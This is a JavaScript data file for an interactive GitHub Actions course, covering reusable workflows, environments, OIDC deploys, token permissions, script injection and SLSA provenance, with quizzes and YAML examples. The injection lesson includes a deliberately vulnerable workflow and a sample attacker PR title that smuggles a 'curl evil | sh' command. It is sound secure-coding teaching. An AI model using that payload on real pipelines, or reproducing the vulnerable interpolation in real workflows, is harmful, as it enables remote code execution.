export const chaptersPart2 = [
  {
    n: "05",
    title: "Reusable Workflows & Composite Actions",
    lessons: [
      {
        id: "composite",
        title: "Composite Actions (action.yml)",
        subtitle: "Bundle multi-step setup logic once under .github/actions/<name>/action.yml",
        quiz: {
          q: "In a composite action's `run:` step, how is `shell:` configured?",
          options: [
            "Optional—composite actions inherit bash automatically",
            "Required—every `run:` step inside `using: composite` must declare `shell:` explicitly",
            "Composite actions cannot execute shell steps"
          ],
          answer: 1,
          explain: "Unlike workflows, composite actions require `shell: bash` (or pwsh/sh) on every `run:` step."
        },
        steps: [
          {
            tag: "CODE",
            title: "Composite action.yml runs natively in our WASM simulator",
            body: "Click <strong>▶ Simulate</strong>: the simulator detects <code>runs.using: composite</code> and validates inputs, outputs, and steps cleanly.",
            file: ".github/actions/setup-app/action.yml",
            code: `name: Setup & Verify App
description: Shared toolchain bootstrap
inputs:
  go-version:
    description: Go toolchain version
    required: true
    default: "1.25"
outputs:
  cache-hit:
    description: Whether cache hit occurred
    value: \${{ steps.prep.outputs.hit }}

runs:
  using: composite
  steps:
    - id: prep
      name: Bootstrap environment
      shell: bash
      run: |
        printf "bootstrapping go=%s\\n" "\${{ inputs.go-version }}"
        echo "hit=true" >> "$GITHUB_OUTPUT"`,
            activeLines: [14, 15, 18, 21],
            runtimeTitle: "Composite Step Expansion",
            runtimeBadge: "mode: action",
            viz: [
              {
                type: "flow",
                title: "Caller -> Composite Action",
                nodes: [
                  { label: "uses: ./.github/actions/setup-app", state: "is-done" },
                  { label: "using: composite", state: "is-active" },
                  { label: "outputs.cache-hit", state: "is-done" }
                ]
              }
            ],
            stdout: "Composite Action Valid (1 step(s), using=composite)\n  ✓ [1] Bootstrap environment\n",
            status: { text: "action ok", tone: "ok" }
          }
        ]
      },
      {
        id: "reusable-call",
        title: "Reusable Workflows (workflow_call)",
        subtitle: "Standardize org-wide CI & release jobs with typed inputs and strict secrets",
        quiz: {
          q: "What is a security advantage of passing `secrets: { DEPLOY_KEY: ... }` explicitly instead of `secrets: inherit` across repositories?",
          options: [
            "Only explicit least-privilege secrets reach the called workflow",
            "`secrets: inherit` fails on Ubuntu runners",
            "Explicit secrets bypass environment approvals"
          ],
          answer: 0,
          explain: "Explicit secret mapping follows least privilege and guarantees external/internal reusable workflows don't inspect unrelated org secrets."
        },
        steps: [
          {
            tag: "PATTERN",
            title: "Caller jobs delegate whole VM graphs via uses:",
            body: "Unlike composite actions (which splice <em>steps</em> into your job), reusable workflows expose <code>on.workflow_call</code> and allocate full parallel <em>jobs</em>.",
            file: ".github/workflows/caller.yml",
            code: `name: Caller Workflow
on:
  push:
    branches: [main]

permissions:
  contents: read

jobs:
  standard_ci:
    uses: my-org/ci-templates/.github/workflows/go-service.yml@v2
    with:
      service-name: orders-api
      run-race: true
    secrets: inherit

  notify:
    needs: standard_ci
    runs-on: ubuntu-latest
    timeout-minutes: 5
    steps:
      - run: echo "reusable workflow standard_ci completed ✓"`,
            activeLines: [10, 11, 12, 15, 18],
            runtimeTitle: "Reusable Workflow Call",
            runtimeBadge: "workflow_call",
            viz: [
              {
                type: "ptr",
                title: "Caller -> Org Reusable Template",
                from: { name: "standard_ci", type: "job.uses", value: "go-service.yml@v2" },
                to: { name: "Template Jobs", type: "isolated VMs", value: "lint + test + scan ✓", changed: true }
              }
            ]
          }
        ]
      }
    ]
  },
  {
    n: "06",
    title: "Environments, Approvals & Secrets",
    lessons: [
      {
        id: "environments",
        title: "Deployment Environments & Reviewers",
        subtitle: "Pause production deploys for human approval and branch restriction gates",
        quiz: {
          q: "When are environment-scoped secrets decrypted and injected into a job?",
          options: [
            "Immediately on PR open",
            "Only AFTER manual reviewers, wait timers, and branch rules pass",
            "During workflow parsing before jobs start"
          ],
          answer: 1,
          explain: "GitHub holds the job in `waiting` state and refuses to release environment secrets or OIDC claims until every protection rule clears."
        },
        steps: [
          {
            tag: "PATTERN",
            title: "Separate CI checks from gated production promotion",
            body: "Configure <code>environment:</code> with a URL and reviewer rules so untrusted branches cannot mint production deploy credentials.",
            file: ".github/workflows/deploy-env.yml",
            code: `name: Gated Environment Deploy
on:
  push:
    branches: [main]

permissions:
  contents: read
  deployments: write

jobs:
  build:
    runs-on: ubuntu-latest
    timeout-minutes: 10
    steps:
      - run: echo "artifact verified"

  deploy_prod:
    needs: build
    runs-on: ubuntu-latest
    timeout-minutes: 10
    environment:
      name: production
      url: https://api.example.com
    steps:
      - name: Deploy behind approval gate
        run: echo "approved -> promoting build to production"`,
            activeLines: [18, 21, 22, 23],
            runtimeTitle: "Deployment Protection Gate",
            runtimeBadge: "approval required",
            viz: [
              {
                type: "flow",
                title: "Protection Rules Pipeline",
                nodes: [
                  { label: "build ok", state: "is-done" },
                  { label: "branch == main?", state: "is-done" },
                  { label: "Reviewer Sign-Off", state: "is-active" },
                  { label: "Unlock Secrets ✓", state: "is-done" }
                ]
              }
            ]
          }
        ]
      },
      {
        id: "oidc",
        title: "Secretless Cloud Deploys via OIDC",
        subtitle: "Exchange short-lived JWT tokens with AWS IAM, GCP Workload Identity, or Azure",
        quiz: {
          q: "Which permission is required at the job or workflow level to request a GitHub OIDC JWT?",
          options: [
            "contents: write",
            "id-token: write",
            "security-events: write"
          ],
          answer: 1,
          explain: "`id-token: write` allows the runner to request an OIDC JWT bound to repo, branch, and environment claims."
        },
        steps: [
          {
            tag: "PATTERN",
            title: "Zero static AWS/GCP keys stored in GitHub Secrets",
            body: "Grant <code>id-token: write</code> exclusively on the deploy job. Cloud IAM verifies the signed OIDC JWT <code>sub</code> claim (e.g., <code>repo:org/app:environment:production</code>).",
            file: ".github/workflows/oidc.yml",
            code: `name: OIDC Cloud Deploy
on:
  push:
    branches: [main]

permissions:
  contents: read

jobs:
  deploy_aws:
    runs-on: ubuntu-latest
    timeout-minutes: 10
    environment: production
    permissions:
      id-token: write
      contents: read
    steps:
      - uses: actions/checkout@v4
      - name: Assume AWS Role via OIDC
        uses: aws-actions/configure-aws-credentials@v4
        with:
          role-to-assume: arn:aws:iam::123456789012:role/gha-prod-deploy
          aws-region: us-east-1
      - name: Deploy with short-lived STS credentials
        run: echo "assumed short-lived IAM credentials via OIDC JWT ✓"`,
            activeLines: [14, 15, 20, 22],
            runtimeTitle: "OIDC Token Exchange",
            runtimeBadge: "id-token: write",
            viz: [
              {
                type: "ptr",
                title: "Zero Static Cloud Keys",
                from: { name: "GitHub OIDC", type: "signed JWT", value: "sub=repo:...:env:prod" },
                to: { name: "AWS STS", type: "15m temp creds", value: "AssumeRoleWithWebIdentity ✓", changed: true }
              }
            ]
          }
        ]
      }
    ]
  },
  {
    n: "07",
    title: "Supply Chain Security & Hardening",
    lessons: [
      {
        id: "permissions",
        title: "Least-Privilege GITHUB_TOKEN Permissions",
        subtitle: "Default-deny top-level permissions and elevate only the jobs that need writes",
        quiz: {
          q: "What does top-level `permissions: {}` enforce across your workflow?",
          options: [
            "Grants admin rights to every step",
            "Drops all default GITHUB_TOKEN permissions; each job must request exact minimal scopes",
            "Disables workflow triggers on pull requests"
          ],
          answer: 1,
          explain: "`permissions: {}` zeroes out GITHUB_TOKEN globally so every job begins with zero token capability unless declared explicitly."
        },
        steps: [
          {
            tag: "PATTERN",
            title: "Deny all at workflow root, grant read per job",
            body: "Even if a dependency introduces a postinstall compromise during <code>test</code>, it cannot open releases or push commits when <code>permissions:</code> is constrained to <code>contents: read</code>.",
            file: ".github/workflows/permissions.yml",
            code: `name: Minimal Token Scopes
on: [pull_request]

permissions: {}

jobs:
  test:
    runs-on: ubuntu-latest
    timeout-minutes: 10
    permissions:
      contents: read
    steps:
      - uses: actions/checkout@v4
      - run: echo "running tests with read-only contents scope"

  comment_pr:
    needs: test
    runs-on: ubuntu-latest
    timeout-minutes: 5
    permissions:
      pull-requests: write
    steps:
      - run: echo "posting coverage comment using pull-requests:write only"`,
            okLines: [4, 10, 11, 20, 21],
            runtimeTitle: "Scoped GITHUB_TOKEN Matrix",
            runtimeBadge: "least privilege",
            viz: [
              {
                type: "map",
                title: "Per-Job Capability Isolation",
                entries: [
                  { k: "workflow default", v: "{} (zero scopes)", state: "ok" },
                  { k: "test job", v: "contents: read", state: "ok" },
                  { k: "comment_pr job", v: "pull-requests: write", state: "changed" }
                ]
              }
            ]
          }
        ]
      },
      {
        id: "injection",
        title: "Script Injection & Third-Party Pinning",
        subtitle: "Never interpolate untrusted PR/issue fields directly inside run: shell blocks",
        lab: { kind: "injection" },
        quiz: {
          q: "Why does the WASM linter flag `echo \"${{ github.event.pull_request.title }}\"` inside a `run:` script?",
          options: [
            "PR titles are too long for echo",
            "GitHub expands ${{ }} BEFORE bash parses quotes—an attacker can break out and run arbitrary commands",
            "Because pull_request.title is always null"
          ],
          answer: 1,
          explain: "Binding untrusted fields through step `env:` (`\"$PR_TITLE\"`) passes user data as an opaque OS variable so bash never interprets it as shell syntax."
        },
        steps: [
          {
            tag: "WATCH OUT",
            title: "Direct ${{ github.event.pull_request.title }} is RCE in bash",
            body: "Click <strong>▶ Simulate</strong> to watch our WASM security linter catch script injection, then use the <strong>Live Lab</strong> to compare direct interpolation vs safe <code>env:</code> binding.",
            file: ".github/workflows/unsafe-injection.yml",
            code: `name: Vulnerable vs Hardened
on: [pull_request]
permissions:
  contents: read

jobs:
  lint_title:
    runs-on: ubuntu-latest
    timeout-minutes: 5
    steps:
      - name: UNSAFE example caught by WASM lint
        run: |
          echo "Checking PR: \${{ github.event.pull_request.title }}"`,
            errLines: [12],
            runtimeTitle: "Expression Expansion Hazard",
            runtimeBadge: "CWE-94 Injection",
            viz: [
              {
                type: "ptr",
                err: true,
                title: "Pre-Shell Text Substitution Bug",
                from: { name: "Attacker PR Title", type: "untrusted", value: 'fix"; curl evil | sh #' },
                to: { name: "Bash Script", type: "parsed syntax", value: "executes injected shell!", changed: false }
              }
            ]
          },
          {
            tag: "PATTERN",
            title: "Pass via env: and pin third-party actions by commit SHA",
            body: "Move untrusted fields into step <code>env:</code>, quote <code>\"$PR_TITLE\"</code> in bash, and pin external actions by full 40-char SHA with version comment.",
            file: ".github/workflows/safe-pinning.yml",
            code: `name: Hardened PR Check
on: [pull_request]
permissions:
  contents: read

jobs:
  lint_title:
    runs-on: ubuntu-latest
    timeout-minutes: 5
    steps:
      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683 # v4.2.2
      - name: Safe env-bound PR title check
        env:
          PR_TITLE: \${{ github.event.pull_request.title }}
        run: |
          printf "Safe PR Title: %s\\n" "$PR_TITLE"`,
            okLines: [11, 13, 14, 16],
            runtimeTitle: "Out-of-Band Env Binding",
            runtimeBadge: "SHA pinned + env safe",
            viz: [
              {
                type: "mem",
                title: "Hardened Step Boundaries",
                items: [
                  { name: "env.PR_TITLE", type: "opaque string", value: "never parsed as bash syntax ✓", state: "ok" },
                  { name: "checkout pin", type: "40-char SHA", value: "immutable target commit ✓", state: "ok" }
                ]
              }
            ]
          }
        ]
      }
    ]
  },
  {
    n: "08",
    title: "Artifacts, SBOM & Provenance",
    lessons: [
      {
        id: "attestations",
        title: "SLSA Provenance & Build Attestations",
        subtitle: "Cryptographically bind release binaries to the exact GitHub workflow commit",
        quiz: {
          q: "Which scopes must a build job hold to publish signed SLSA provenance with `actions/attest-build-provenance`?",
          options: [
            "id-token: write and attestations: write",
            "packages: read only",
            "deployments: write only"
          ],
          answer: 0,
          explain: "Fulcio/Sigstore signing uses `id-token: write` for OIDC identity and `attestations: write` to attach the signed bundle to your repo."
        },
        steps: [
          {
            tag: "PATTERN",
            title: "Sign artifact SHA-256 digests with Sigstore OIDC",
            body: "Downstream users verify binaries with <code>gh attestation verify</code> to prove the artifact came directly from your protected <code>main</code> workflow.",
            file: ".github/workflows/attest.yml",
            code: `name: Provenance & Attestation
on:
  push:
    tags: ["v*"]

permissions:
  contents: read

jobs:
  build_and_attest:
    runs-on: ubuntu-latest
    timeout-minutes: 15
    permissions:
      id-token: write
      attestations: write
      contents: read
    steps:
      - uses: actions/checkout@v4
      - name: Build & hash artifact
        run: echo "sha256:9f86d081884c  app-linux-amd64"
      - name: Generate SLSA Build Provenance
        uses: actions/attest-build-provenance@v2
        with:
          subject-path: dist/app-linux-amd64`,
            okLines: [13, 14, 15, 22],
            runtimeTitle: "Sigstore Keyless Attestation",
            runtimeBadge: "SLSA Level 2+",
            viz: [
              {
                type: "flow",
                title: "Build -> Hash -> OIDC Sign -> Verify",
                nodes: [
                  { label: "dist/app SHA-256", state: "is-done" },
                  { label: "OIDC id-token", state: "is-active" },
                  { label: "Sigstore Bundle ✓", state: "is-done" }
                ]
              }
            ]
          }
        ]
      }
    ]
  }
];
